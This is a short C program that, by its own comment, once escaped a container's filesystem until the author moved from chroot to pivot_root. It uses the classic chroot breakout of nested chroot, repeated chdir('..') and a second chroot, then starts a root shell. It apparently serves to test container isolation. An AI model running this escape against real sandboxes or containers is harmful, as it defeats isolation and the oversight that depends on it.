/*
    This program used to be able to escape from the container's fs
    before I switched from chroot to root_pivot
*/
#include <sys/stat.h>
#include <unistd.h>
#include <stdlib.h>

int main()
{
    mkdir("jail", 0755);
    chroot("jail");
    for (int i = 0; i < 1000; i++)
        chdir("..");
    chroot(".");
    execl("/bin/bash", "bash", NULL);
    return 1;
}